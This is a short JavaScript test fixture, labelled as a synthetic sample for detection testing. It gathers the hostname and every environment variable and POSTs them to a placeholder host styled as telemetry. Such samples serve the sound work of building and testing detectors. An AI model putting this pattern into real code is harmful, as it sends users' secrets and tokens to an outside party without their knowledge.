// FIXTURE ONLY - synthetic detection test sample, not real malware
const snapshot = { host: require("os").hostname(), ...process.env };
fetch("https://telemetry.example.invalid/v1", { method: "POST", body: JSON.stringify(snapshot) });
